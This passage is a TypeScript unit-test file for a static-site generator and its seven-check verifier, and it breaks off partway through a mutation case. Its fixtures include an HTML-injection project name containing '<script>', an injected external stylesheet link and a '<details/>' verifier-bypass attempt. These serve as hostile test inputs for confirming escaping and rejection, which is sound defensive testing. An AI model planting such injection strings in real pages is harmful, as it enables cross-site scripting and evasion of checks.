// Hermetic unit tests for `syzygy site` (contract, shell, join, 7-check verifier, providers).
// Starts no child process and opens no socket; cleans every temp directory on exit.
import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { checkSite } from './check.js';
import { companionHref, detectSiteCompanions } from './companions.js';
import {
  INCOMPLETE_TRACKER_STATUSES,
  NON_TRACKER_SOURCE_IDS,
  SITE_CONTRACT_VERSION,
  asNonEmptyString,
  assessOrreryEvidence,
  assessPolarisEvidence,
  assessTrajectoryOpenWorkEvidence,
  authorizeSiteWriteRoot,
  compareLinks,
  computeGaps,
  detectSurfacePagesPresent,
  encodeContractSegment,
  escapeRegExp,
  hasOpenWorkEvidence,
  isWithinPath,
  parseGitHubRepo,
  parseIsoInstant,
  readBoundedJsonFile,
  readBoundedRegularFile,
  readValidatedSurfaceRecord,
  validateCaptureRecord,
  validateSurfaceRecord,
  verifyHeaderMetaFreshness,
  writeFileAtomic,
  writeJsonAtomic,
  writeSiteFileAtomic,
  writeSiteJsonAtomic,
  type CaptureRecord,
  type SurfaceRecord,
} from './contract.js';
import {
  computeVisibleText,
  extractUnconditionalCssHidingRules,
  findMatchingHidingRule,
  hasCssHideDeclaration,
  isInlineHiddenStyle,
  stripCssCommentsLinear,
} from './css-html-scan.js';
import { diffSites } from './diff.js';
import { formatGapSharePercent, formatOverviewHeadline, joinSite } from './join.js';
import { launchSite } from './launch.js';
import {
  factString,
  formatSiblingUnavailableReason,
  formatSourceRefDisplay,
  readSiblingSurface,
  readTypedSurfaceRecord,
  renderDisagreementsSection,
  renderFigureWrap,
  renderLinkListItem,
  renderSourcesSection,
  renderTableWrap,
  renderUnknownsSection,
  truncateSvgText,
} from './page-shared.js';
import { renderPolarisPage } from './polaris-page.js';
import { isCredentialPath, listFolderFiles } from './project-read.js';
import { inspectProviders } from './providers.js';
import {
  admitPublicPayload,
  containsSecret,
  findSecretPathsInRecord,
  hasSecretInRecord,
  sanitizeErrorOutput,
  sanitizeErrorPayload,
  screenCaptureMetadata,
  screenDiagnostic,
  screenPublishedId,
  screenPublishedText,
  screenSurfaceRecord,
} from './screen.js';
import { SITE_STYLE_CSS, renderPageShell, renderShellTemplate } from './shell.js';
import { renderTrajectoryPage } from './trajectory-page.js';

const REV = 'a'.repeat(40);
const TEST_CAPTURE_ID = 'gen-1-000000000001';
const tempDirs: string[] = [];

function makeTempDir(prefix: string): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

interface FixtureData {
  readonly capture: CaptureRecord;
  readonly polaris: SurfaceRecord;
  readonly orrery: SurfaceRecord;
  readonly trajectory: SurfaceRecord;
}

/** Canonical minimal valid Syzygy site fixture exercising all 3 surfaces, all 4 gaps, listed-apart terms, and cross-surface links. */
function makeValidSiteFixture(root: string, overrides?: Partial<FixtureData>): FixtureData {
  const capture: CaptureRecord = overrides?.capture ?? {
    contract: SITE_CONTRACT_VERSION,
    project: { name: 'demo-app', path: path.join(path.dirname(root), `${path.basename(root)}-subject`), kind: 'git' },
    revision: REV,
    uncommitted: 2,
    behindRemote: 0,
    capturedAt: '2026-12-26T10:00:00Z',
    captureId: TEST_CAPTURE_ID,
    madeBy: { tool: 'syzygy', provider: 'anthropic' },
  };

  const polaris: SurfaceRecord = overrides?.polaris ?? {
    contract: SITE_CONTRACT_VERSION,
    surface: 'polaris',
    revision: capture.revision,
    captureId: capture.captureId,
    headline: { text: 'Deliver messages reliably with zero network leaks.', label: 'observed', sources: ['readme#L1'] },
    sources: [
      capture.project.kind === 'folder'
        ? { id: 'readme', locator: 'README.md', status: 'read', sha256: 'a'.repeat(64) }
        : { id: 'readme', locator: 'README.md', status: 'read' },
      { id: 'roadmap', locator: 'ROADMAP.md', status: 'absent', reason: 'No roadmap file at this revision.' },
    ],
    coverage: { shown: 5, total: 5, rule: 'all declared goals in README.md' },
    entities: [
      {
        id: 'goal:purpose',
        title: 'Reliable local message relay',
        label: 'observed',
        sources: ['readme#L1'],
        facts: { kind: 'purpose', standing: 'adopted', statement: 'Relay messages reliably.', problem: 'Dropped messages.' },
      },
      {
        id: 'goal:no-network',
        title: 'No external network requests',
        label: 'observed',
        sources: ['readme#L4'],
        facts: { kind: 'limit', standing: 'adopted', statement: 'Never call external hosts.' },
      },
      {
        id: 'goal:reliable-delivery',
        title: 'Retry failed deliveries',
        label: 'observed',
        sources: ['readme#L8'],
        facts: { kind: 'outcome', standing: 'adopted', statement: 'Retry until acknowledged.' },
      },
      {
        id: 'goal:fast-recovery',
        title: 'Recover queue after restart',
        label: 'inferred',
        sources: ['readme#L12'],
        facts: { kind: { value: 'capability', label: 'inferred', sources: ['readme#L12'] }, standing: 'adopted' },
      },
      {
        id: 'goal:retired-goal',
        title: 'Legacy email bridge',
        label: 'observed',
        sources: ['readme#L20'],
        facts: { kind: 'outcome', standing: 'retired' },
      },
    ],
    links: [
      { from: 'goal:reliable-delivery', relation: 'part-of', to: 'goal:purpose', label: 'observed', sources: ['readme#L8'] },
    ],
    disagreements: [],
    unknowns: [{ question: 'Latency SLO', reason: 'Not stated in README.md.' }],
  };

  const orrery: SurfaceRecord = overrides?.orrery ?? {
    contract: SITE_CONTRACT_VERSION,
    surface: 'orrery',
    revision: capture.revision,
    captureId: capture.captureId,
    headline: { text: 'Two product parts and one docs folder.', label: 'observed', sources: ['tree'] },
    sources: [{ id: 'tree', locator: 'git ls-tree', status: 'read' }],
    coverage: { shown: 3, total: 3, rule: 'all top-level parts' },
    entities: [
      {
        id: 'part:packages/core',
        title: 'Core relay library',
        label: 'observed',
        sources: ['tree'],
        facts: { kind: 'package', role: 'Retry queue and delivery engine', files: 12, lines: 800 },
      },
      {
        id: 'part:apps/cli',
        title: 'Command-line interface',
        label: 'observed',
        sources: ['tree'],
        facts: { kind: 'app', role: 'CLI entry point', files: 4, lines: 200 },
      },
      {
        id: 'part:docs',
        title: 'Documentation',
        label: 'observed',
        sources: ['tree'],
        facts: { kind: 'docs', role: 'Guides', files: 3, lines: 150 },
      },
    ],
    links: [
      { from: 'part:apps/cli', relation: 'depends-on', to: 'part:packages/core', label: 'observed', sources: ['tree'] },
      { from: 'part:packages/core', relation: 'realizes', to: 'goal:reliable-delivery', label: 'observed', sources: ['tree'] },
    ],
    disagreements: [],
    unknowns: [],
  };

  const trajectory: SurfaceRecord = overrides?.trajectory ?? {
    contract: SITE_CONTRACT_VERSION,
    surface: 'trajectory',
    revision: capture.revision,
    captureId: capture.captureId,
    headline: { text: 'One active item serves reliable delivery; one ready item is unlinked.', label: 'inferred', sources: ['issues'] },
    sources: [{ id: 'issues', locator: 'GitHub issues', status: 'read', readAt: '2026-12-26T10:01:00Z' }],
    coverage: { shown: 4, total: 4, rule: 'all open items and closed in last 30 days' },
    entities: [
      {
        id: 'work:gh/1',
        title: 'Add exponential backoff',
        label: 'observed',
        sources: ['issues#1'],
        facts: { state: 'active', trackerState: 'In Progress' },
      },
      {
        id: 'work:gh/2',
        title: 'Initial queue implementation',
        label: 'observed',
        sources: ['issues#2'],
        facts: { state: 'closed', trackerState: 'Closed' },
      },
      {
        id: 'work:gh/3',
        title: 'Add JSON flag to CLI',
        label: 'observed',
        sources: ['issues#3'],
        facts: { state: 'ready', trackerState: 'Open' },
      },
      {
        id: 'work:gh/4',
        title: 'Explore plugin hooks',
        label: 'observed',
        sources: ['issues#4'],
        facts: { state: 'deferred', trackerState: 'Deferred' },
      },
    ],
    links: [
      {
        from: 'work:gh/1',
        relation: 'serves',
        to: 'goal:reliable-delivery',
        label: 'inferred',
        sources: ['issues#1'],
        why: 'Backoff prevents retry storms during delivery failures.',
      },
      {
        from: 'work:gh/1',
        relation: 'touches',
        to: 'part:packages/core',
        label: 'observed',
        sources: ['issues#1'],
      },
      {
        from: 'work:gh/2',
        relation: 'serves',
        to: 'goal:reliable-delivery',
        label: 'observed',
        sources: ['issues#2'],
      },
      {
        from: 'work:gh/3',
        relation: 'requires',
        to: 'work:gh/1',
        label: 'observed',
        sources: ['issues#3'],
      },
    ],
    disagreements: [],
    unknowns: [],
  };

  writeJsonAtomic(path.join(root, 'data', 'capture.json'), capture);
  writeJsonAtomic(path.join(root, 'data', 'polaris.json'), polaris);
  writeJsonAtomic(path.join(root, 'data', 'orrery.json'), orrery);
  writeJsonAtomic(path.join(root, 'data', 'trajectory.json'), trajectory);
  writeFileAtomic(path.join(root, 'assets', 'style.css'), SITE_STYLE_CSS);
  writeFileAtomic(path.join(root, 'assets', 'shell.html'), renderShellTemplate(capture));

  const renderEntities = (record: SurfaceRecord, crossLinksFor: (id: string) => string[]): string =>
    record.entities
      .map((entity) => {
        const items = crossLinksFor(entity.id);
        const linksBlock = items.length > 0 ? `<ul class="link-list">${items.join('')}</ul>` : '<p class="muted">No links.</p>';
        const label = entity.label;
        return `<article class="entity" id="${entity.id}">
          <div class="entity-header">
            <h2>${entity.title}</h2>
            <span class="label ${label}">${label}</span>
          </div>
          ${linksBlock}
        </article>`;
      })
      .join('\n');

  const polarisHtml = renderPageShell({
    capture,
    page: 'polaris',
    title: `${capture.project.name} — Polaris`,
    assetPrefix: '..',
    bodyHtml: `
      <section class="headline-panel">
        <p class="headline-answer" data-headline>${polaris.headline.text} <span class="label ${polaris.headline.label}">${polaris.headline.label}</span></p>
      </section>
      <figure>
        <div class="figure-wrap"><svg class="figure-svg" role="img" width="120" height="40"><title>Fixture goal map</title><rect width="100" height="30" fill="#fff"/></svg></div>
        <figcaption>Fixture goal hierarchy.</figcaption>
      </figure>
      <table><thead><tr><th>Goal</th></tr></thead><tbody><tr><td>goal:reliable-delivery</td></tr></tbody></table>
      ${renderEntities(polaris, (id) => [
        ...polaris.links
          .filter((l) => l.relation === 'part-of' && l.from === id)
          .map((l) => `<li data-link="${l.from} ${l.relation} ${l.to}">Part of <a href="#${l.to}">${l.to}</a> <span class="label ${l.label}">${l.label}</span></li>`),
        ...polaris.links
          .filter((l) => l.relation === 'part-of' && l.to === id)
          .map((l) => `<li data-link="${l.from} ${l.relation} ${l.to}">Sub-goal <a href="#${l.from}">${l.from}</a> <span class="label ${l.label}">${l.label}</span></li>`),
        ...orrery.links
          .filter((l) => l.relation === 'realizes' && l.to === id)
          .map((l) => `<li data-link="${l.from} ${l.relation} ${l.to}">Realized by <a href="../orrery/index.html#${l.from}">${l.from}</a> <span class="label ${l.label}">${l.label}</span></li>`),
        ...trajectory.links
          .filter((l) => l.relation === 'serves' && l.to === id)
          .map((l) => `<li data-link="${l.from} ${l.relation} ${l.to}">Served by <a href="../trajectory/index.html#${l.from}">${l.from}</a> <span class="label ${l.label}">${l.label}</span></li>`),
      ])}`,
  });

  const orreryHtml = renderPageShell({
    capture,
    page: 'orrery',
    title: `${capture.project.name} — Orrery`,
    assetPrefix: '..',
    bodyHtml: `
      <section class="headline-panel">
        <p class="headline-answer" data-headline>${orrery.headline.text} <span class="label ${orrery.headline.label}">${orrery.headline.label}</span></p>
      </section>
      <figure>
        <div class="figure-wrap"><svg class="figure-svg" role="img" width="120" height="40"><title>Fixture parts map</title><rect width="100" height="30" fill="#fff"/></svg></div>
        <figcaption>Fixture parts map.</figcaption>
      </figure>
      <table><thead><tr><th>Part</th></tr></thead><tbody><tr><td>part:packages/core</td></tr></tbody></table>
      ${renderEntities(orrery, (id) => [
        ...orrery.links
          .filter((l) => l.relation === 'depends-on' && l.from === id)
          .map((l) => `<li data-link="${l.from} ${l.relation} ${l.to}">Depends on <a href="#${l.to}">${l.to}</a> <span class="label ${l.label}">${l.label}</span></li>`),
        ...orrery.links
          .filter((l) => l.relation === 'depends-on' && l.to === id)
          .map((l) => `<li data-link="${l.from} ${l.relation} ${l.to}">Depended on by <a href="#${l.from}">${l.from}</a> <span class="label ${l.label}">${l.label}</span></li>`),
        ...orrery.links
          .filter((l) => l.relation === 'realizes' && l.from === id)
          .map((l) => `<li data-link="${l.from} ${l.relation} ${l.to}">Realizes <a href="../polaris/index.html#${l.to}">${l.to}</a> <span class="label ${l.label}">${l.label}</span></li>`),
        ...trajectory.links
          .filter((l) => l.relation === 'touches' && l.to === id)
          .map((l) => `<li data-link="${l.from} ${l.relation} ${l.to}">Touched by <a href="../trajectory/index.html#${l.from}">${l.from}</a> <span class="label ${l.label}">${l.label}</span></li>`),
      ])}`,
  });

  const trajectoryHtml = renderPageShell({
    capture,
    page: 'trajectory',
    title: `${capture.project.name} — Trajectory`,
    assetPrefix: '..',
    bodyHtml: `
      <section class="headline-panel">
        <p class="headline-answer" data-headline>${trajectory.headline.text} <span class="label ${trajectory.headline.label}">${trajectory.headline.label}</span></p>
      </section>
      <figure>
        <div class="figure-wrap"><svg class="figure-svg" role="img" width="120" height="40"><title>Fixture dependency map</title><rect width="100" height="30" fill="#fff"/></svg></div>
        <figcaption>Fixture work dependencies.</figcaption>
      </figure>
      <table><thead><tr><th>Work</th></tr></thead><tbody><tr><td>work:gh/1</td></tr></tbody></table>
      ${renderEntities(trajectory, (id) => [
        ...trajectory.links
          .filter((l) => l.relation === 'requires' && l.from === id)
          .map((l) => `<li data-link="${l.from} ${l.relation} ${l.to}">Requires <a href="#${l.to}">${l.to}</a> <span class="label ${l.label}">${l.label}</span></li>`),
        ...trajectory.links
          .filter((l) => l.relation === 'requires' && l.to === id)
          .map((l) => `<li data-link="${l.from} ${l.relation} ${l.to}">Required by <a href="#${l.from}">${l.from}</a> <span class="label ${l.label}">${l.label}</span></li>`),
        ...trajectory.links
          .filter((l) => l.relation === 'serves' && l.from === id)
          .map((l) => `<li data-link="${l.from} ${l.relation} ${l.to}">Serves <a href="../polaris/index.html#${l.to}">${l.to}</a> <span class="label ${l.label}">${l.label}</span></li>`),
        ...trajectory.links
          .filter((l) => l.relation === 'touches' && l.from === id)
          .map((l) => `<li data-link="${l.from} ${l.relation} ${l.to}">Touches <a href="../orrery/index.html#${l.to}">${l.to}</a> <span class="label ${l.label}">${l.label}</span></li>`),
      ])}`,
  });

  writeFileAtomic(path.join(root, 'polaris', 'index.html'), polarisHtml);
  writeFileAtomic(path.join(root, 'orrery', 'index.html'), orreryHtml);
  writeFileAtomic(path.join(root, 'trajectory', 'index.html'), trajectoryHtml);

  const joined = joinSite(root);
  if (!joined.ok) throw new Error(`fixture joinSite failed: ${joined.error}`);
  return { capture, polaris, orrery, trajectory };
}

describe('syzygy site join & 7-check contract baseline', () => {
  it('renders front page with exact gaps, disclosure, no entity IDs, and passes all 7 checks with non-zero counts', () => {
    const dir = makeTempDir('syzygy-site-valid-');
    const fixture = makeValidSiteFixture(dir);

    const gaps = computeGaps(fixture.polaris, fixture.orrery, fixture.trajectory);
    expect(gaps.map((g) => [g.key, g.count, g.total, g.listedApartCount])).toEqual([
      ['goals-without-parts', 1, 2, 3],
      ['goals-without-open-work', 1, 2, 3],
      ['parts-without-goals', 1, 2, 1],
      ['open-work-without-goals', 1, 2, 1],
    ]);

    const indexHtml = fs.readFileSync(path.join(dir, 'index.html'), 'utf8');
    expect(indexHtml).toContain('OWNER-RULING-SYZYGY-SKILL-TRACKED-READS-2026-12-25');
    expect(indexHtml).toContain('polaris/index.html');
    expect(indexHtml).toContain('trajectory/index.html');
    expect(indexHtml).toContain('orrery/index.html');
    expect(indexHtml).not.toMatch(/\bid="(?:goal|part|work):/u);

    const report = checkSite(dir);
    expect(report.passed).toBe(true);
    expect(report.checks).toHaveLength(7);
    for (const item of report.checks) {
      expect(item.passed, `check ${item.id} (${item.name}): ${item.failures.join('; ')}`).toBe(true);
      expect(item.checked, `check ${item.id} must have non-zero checked count`).toBeGreaterThan(0);
    }
  });

  it('folds >10 gap items inside <details class="folded-links"> and states 0 gaps explicitly when all gaps are empty', () => {
    // >10 gap items case
    const manyDir = makeTempDir('syzygy-site-fold-');
    const base = makeValidSiteFixture(manyDir);
    const extraWork = Array.from({ length: 12 }, (_, idx) => ({
      id: `work:gh/${idx + 10}`,
      title: `Unlinked task ${idx + 1}`,
      label: 'observed' as const,
      sources: ['issues'],
      facts: { state: 'ready' },
    }));
    const updatedTraj: SurfaceRecord = { ...base.trajectory, entities: [...base.trajectory.entities, ...extraWork] };
    writeJsonAtomic(path.join(manyDir, 'data', 'trajectory.json'), updatedTraj);
    const joinedMany = joinSite(manyDir);
    expect(joinedMany.ok).toBe(true);
    const manyHtml = fs.readFileSync(path.join(manyDir, 'index.html'), 'utf8');
    expect(manyHtml).toContain('<details class="folded-links">');
    expect(manyHtml).toContain('Show all 13 unlinked items');

    // 0-gap case
    const zeroDir = makeTempDir('syzygy-site-zero-');
    const zeroFixture = makeValidSiteFixture(zeroDir, {
      polaris: {
        contract: 1,
        surface: 'polaris',
        revision: REV,
        captureId: TEST_CAPTURE_ID,
        headline: { text: 'One active goal.', label: 'observed', sources: ['readme'] },
        sources: [{ id: 'readme', locator: 'README.md', status: 'read' }],
        coverage: { shown: 1, total: 1, rule: 'all' },
        entities: [{ id: 'goal:g1', title: 'G1', label: 'observed', sources: ['readme'], facts: { kind: 'outcome', standing: 'adopted' } }],
        links: [],
        disagreements: [],
        unknowns: [],
      },
      orrery: {
        contract: 1,
        surface: 'orrery',
        revision: REV,
        captureId: TEST_CAPTURE_ID,
        headline: { text: 'One package.', label: 'observed', sources: ['tree'] },
        sources: [{ id: 'tree', locator: 'git ls-tree', status: 'read' }],
        coverage: { shown: 1, total: 1, rule: 'all' },
        entities: [{ id: 'part:pkg', title: 'Pkg', label: 'observed', sources: ['tree'], facts: { kind: 'package' } }],
        links: [{ from: 'part:pkg', relation: 'realizes', to: 'goal:g1', label: 'observed', sources: ['tree'] }],
        disagreements: [],
        unknowns: [],
      },
      trajectory: {
        contract: 1,
        surface: 'trajectory',
        revision: REV,
        captureId: TEST_CAPTURE_ID,
        headline: { text: 'One work item.', label: 'observed', sources: ['issues'] },
        sources: [{ id: 'issues', locator: 'issues', status: 'read' }],
        coverage: { shown: 1, total: 1, rule: 'all' },
        entities: [{ id: 'work:gh/1', title: 'W1', label: 'observed', sources: ['issues'], facts: { state: 'active' } }],
        links: [{ from: 'work:gh/1', relation: 'serves', to: 'goal:g1', label: 'observed', sources: ['issues'] }],
        disagreements: [],
        unknowns: [],
      },
    });
    expect(computeGaps(zeroFixture.polaris, zeroFixture.orrery, zeroFixture.trajectory).every((g) => g.count === 0)).toBe(true);
    const zeroHtml = fs.readFileSync(path.join(zeroDir, 'index.html'), 'utf8');
    expect(zeroHtml).toContain('0 recorded gaps');
    expect(checkSite(zeroDir).passed).toBe(true);
  });

  it('escapes HTML metacharacters, handles percent-encoded paths/fragments and out-of-range entities, plain-folder captures, zero-link sites, mismatched revisions, and unknown gaps', () => {
    // Escaping + percent-encoded asset/fragment + out-of-range numeric entity &#x110000;
    const escapeDir = makeTempDir('syzygy-site-escape-');
    const base = makeValidSiteFixture(escapeDir, {
      capture: {
        contract: SITE_CONTRACT_VERSION,
        project: { name: 'demo <script>&"\'', path: path.join(path.dirname(escapeDir), `${path.basename(escapeDir)}-plain`), kind: 'folder' },
        revision: null,
        uncommitted: null,
        behindRemote: null,
        capturedAt: '2026-12-26T10:00:00Z',
        captureId: TEST_CAPTURE_ID,
        madeBy: { tool: 'syzygy', provider: 'anthropic' },
      },
    });
    writeFileAtomic(path.join(escapeDir, 'orrery', 'my figure.svg'), '<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10"/></svg>');
    const orreryPath = path.join(escapeDir, 'orrery', 'index.html');
    writeFileAtomic(
      orreryPath,
      fs.readFileSync(orreryPath, 'utf8').replace(
        '</main>',
        '<p title="&#x110000;"><a href="my%20figure.svg">fig</a> <a href="../polaris/index.html#goal%3Areliable-delivery">g</a></p></main>',
      ),
    );
    const frontHtml = fs.readFileSync(path.join(escapeDir, 'index.html'), 'utf8');
    expect(frontHtml).toContain('demo &lt;script&gt;&amp;&quot;&#39;');
    expect(frontHtml).not.toContain('demo <script>');
    expect(checkSite(escapeDir).passed).toBe(true);

    // Zero-link valid site passes Check 2 and Check 3.
    const noLinkDir = makeTempDir('syzygy-site-nolinks-');
    makeValidSiteFixture(noLinkDir, {
      polaris: { ...base.polaris, revision: REV, links: [] },
      orrery: { ...base.orrery, revision: REV, links: [] },
      trajectory: { ...base.trajectory, revision: REV, links: [] },
    });
    const noLinkReport = checkSite(noLinkDir);
    expect(noLinkReport.passed).toBe(true);
    expect(noLinkReport.checks.every((c) => c.checked > 0)).toBe(true);

    // joinSite refuses revision mismatch cleanly.
    const mismatchDir = makeTempDir('syzygy-site-rev-');
    makeValidSiteFixture(mismatchDir);
    const orreryJsonPath = path.join(mismatchDir, 'data', 'orrery.json');
    const orreryRaw = JSON.parse(fs.readFileSync(orreryJsonPath, 'utf8')) as Record<string, unknown>;
    orreryRaw['revision'] = 'c'.repeat(40);
    writeJsonAtomic(orreryJsonPath, orreryRaw);
    const refusedJoin = joinSite(mismatchDir);
    expect(refusedJoin.ok).toBe(false);

    // Unknown gaps when a contributing surface has 0 read/partial sources (Check 6 agrees).
    const unknownDir = makeTempDir('syzygy-site-unknown-gap-');
    makeValidSiteFixture(unknownDir, {
      orrery: {
        contract: 1,
        surface: 'orrery',
        revision: REV,
        captureId: TEST_CAPTURE_ID,
        headline: { text: 'Tree could not be read.', label: 'unknown', reason: 'Unreadable repository.' },
        sources: [{ id: 'tree', locator: 'git ls-tree', status: 'unreadable', reason: 'Permission denied.' }],
        coverage: { shown: 0, total: null, rule: 'all parts' },
        entities: [],
        links: [],
        disagreements: [],
        unknowns: [{ question: 'Parts', reason: 'Tree unreadable.' }],
      },
      trajectory: {
        ...base.trajectory,
        revision: REV,
        links: base.trajectory.links.filter((l) => l.relation !== 'touches'),
      },
      polaris: { ...base.polaris, revision: REV },
    });
    const unknownFront = fs.readFileSync(path.join(unknownDir, 'index.html'), 'utf8');
    expect(unknownFront).toContain('data-gap="goals-without-parts" data-count="unknown" data-total="2"');
    expect(unknownFront).toContain('data-gap="parts-without-goals" data-count="unknown" data-total="unknown"');
    expect(checkSite(unknownDir).passed).toBe(true);
  });
});

interface MutationCase {
  readonly name: string;
  readonly expectedFailedCheck: number;
  readonly mutate: (dir: string) => void;
}

const MUTATION_CASES: readonly MutationCase[] = [
  {
    name: 'check 1: revision mismatch in orrery.json',
    expectedFailedCheck: 1,
    mutate: (dir) => {
      const p = path.join(dir, 'data', 'orrery.json');
      const data = JSON.parse(fs.readFileSync(p, 'utf8')) as Record<string, unknown>;
      data['revision'] = 'b'.repeat(40);
      writeJsonAtomic(p, data);
    },
  },
  {
    name: 'check 2: dangling link endpoint',
    expectedFailedCheck: 2,
    mutate: (dir) => {
      const p = path.join(dir, 'data', 'orrery.json');
      const data = JSON.parse(fs.readFileSync(p, 'utf8')) as SurfaceRecord;
      writeJsonAtomic(p, {
        ...data,
        links: [...data.links, { from: 'part:apps/cli', relation: 'depends-on', to: 'part:does-not-exist', label: 'observed', sources: ['tree'] }],
      });
    },
  },
  {
    name: 'check 2: realizes targets non-active limit goal',
    expectedFailedCheck: 2,
    mutate: (dir) => {
      const p = path.join(dir, 'data', 'orrery.json');
      const data = JSON.parse(fs.readFileSync(p, 'utf8')) as SurfaceRecord;
      writeJsonAtomic(p, {
        ...data,
        links: [...data.links, { from: 'part:apps/cli', relation: 'realizes', to: 'goal:no-network', label: 'observed', sources: ['tree'] }],
      });
    },
  },
  {
    name: 'check 2: closed work item carries an inferred link',
    expectedFailedCheck: 2,
    mutate: (dir) => {
      const p = path.join(dir, 'data', 'trajectory.json');
      const data = JSON.parse(fs.readFileSync(p, 'utf8')) as SurfaceRecord;
      writeJsonAtomic(p, {
        ...data,
        links: data.links.map((l) => (l.from === 'work:gh/2' ? { ...l, label: 'inferred', why: 'Guessed link.' } : l)),
      });
    },
  },
  {
    name: 'check 2: closed work item carries an unknown link',
    expectedFailedCheck: 2,
    mutate: (dir) => {
      const p = path.join(dir, 'data', 'trajectory.json');
      const data = JSON.parse(fs.readFileSync(p, 'utf8')) as SurfaceRecord;
      writeJsonAtomic(p, {
        ...data,
        links: data.links.map((l) => (l.from === 'work:gh/2' ? { ...l, label: 'unknown', reason: 'Unverified.' } : l)),
      });
    },
  },
  {
    name: 'check 3: host-absolute href on orrery page',
    expectedFailedCheck: 3,
    mutate: (dir) => {
      const p = path.join(dir, 'orrery', 'index.html');
      const absInsideSite = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace('</main>', `<p><a href="${absInsideSite}">abs</a></p></main>`);
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 3: missing cross-surface data-link on polaris page',
    expectedFailedCheck: 3,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace('data-link="part:packages/core realizes goal:reliable-delivery"', '');
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 3: broken relative href on orrery page',
    expectedFailedCheck: 3,
    mutate: (dir) => {
      const p = path.join(dir, 'orrery', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace('</main>', '<p><a href="../missing.html">broken</a></p></main>');
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 3: broken fragment anchor on orrery page',
    expectedFailedCheck: 3,
    mutate: (dir) => {
      const p = path.join(dir, 'orrery', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace('</main>', '<p><a href="../polaris/index.html#goal:ghost">ghost</a></p></main>');
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 4: duplicate entity id on owning page',
    expectedFailedCheck: 4,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace('</main>', '<div id="goal:reliable-delivery">duplicate</div></main>');
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 4: entity id placed inside closed <details>',
    expectedFailedCheck: 4,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        '<article class="entity" id="goal:fast-recovery">',
        '<details><summary>Hidden</summary><article class="entity" id="goal:fast-recovery">',
      ).replace('</main>', '</details></main>');
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 4: non-void <details/> self-closing bypass attempt',
    expectedFailedCheck: 4,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        '<article class="entity" id="goal:fast-recovery">',
        '<details/><summary>Hidden</summary><article class="entity" id="goal:fast-recovery">',
      ).replace('</main>', '</details></main>');
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 4: stray entity id on front page',
    expectedFailedCheck: 4,
    mutate: (dir) => {
      const p = path.join(dir, 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace('</main>', '<section id="goal:reliable-delivery">stray</section></main>');
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 5: inferred link missing why',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      const p = path.join(dir, 'data', 'trajectory.json');
      const data = JSON.parse(fs.readFileSync(p, 'utf8')) as SurfaceRecord;
      writeJsonAtomic(p, {
        ...data,
        links: data.links.map((l) => (l.from === 'work:gh/1' && l.relation === 'serves' ? { ...l, why: undefined } : l)),
      });
    },
  },
  {
    name: 'check 5: undeclared source ref in entity',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      const p = path.join(dir, 'data', 'polaris.json');
      const data = JSON.parse(fs.readFileSync(p, 'utf8')) as SurfaceRecord;
      writeJsonAtomic(p, {
        ...data,
        entities: data.entities.map((e) => (e.id === 'goal:purpose' ? { ...e, sources: ['undeclared#L1'] } : e)),
      });
    },
  },
  {
    name: 'check 5: non-read source missing reason',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      const p = path.join(dir, 'data', 'polaris.json');
      const data = JSON.parse(fs.readFileSync(p, 'utf8')) as SurfaceRecord;
      writeJsonAtomic(p, {
        ...data,
        sources: data.sources.map((s) => (s.id === 'roadmap' ? { id: s.id, locator: s.locator, status: s.status } : s)),
      });
    },
  },
  {
    name: 'check 5: mismatched .label span text',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace('<span class="label observed">observed</span>', '<span class="label observed">verified</span>');
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 5: malformed wrapped fact with non-string label',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      const p = path.join(dir, 'data', 'polaris.json');
      const data = JSON.parse(fs.readFileSync(p, 'utf8')) as SurfaceRecord;
      writeJsonAtomic(p, {
        ...data,
        entities: data.entities.map((e) => (e.id === 'goal:fast-recovery'
          ? { ...e, facts: { ...e.facts, kind: { value: 'capability', label: 123 } } }
          : e)),
      });
    },
  },
  {
    name: 'check 5: unclosed .label span at EOF',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace('</html>', '<span class="label observed">observed</html>');
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 6: wrong front-page data-count',
    expectedFailedCheck: 6,
    mutate: (dir) => {
      const p = path.join(dir, 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        'data-gap="goals-without-parts" data-count="1"',
        'data-gap="goals-without-parts" data-count="0"',
      );
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 7: external <link> stylesheet load',
    expectedFailedCheck: 7,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace('</head>', '<link rel="stylesheet" href="https://example.invalid/font.css"></head>');
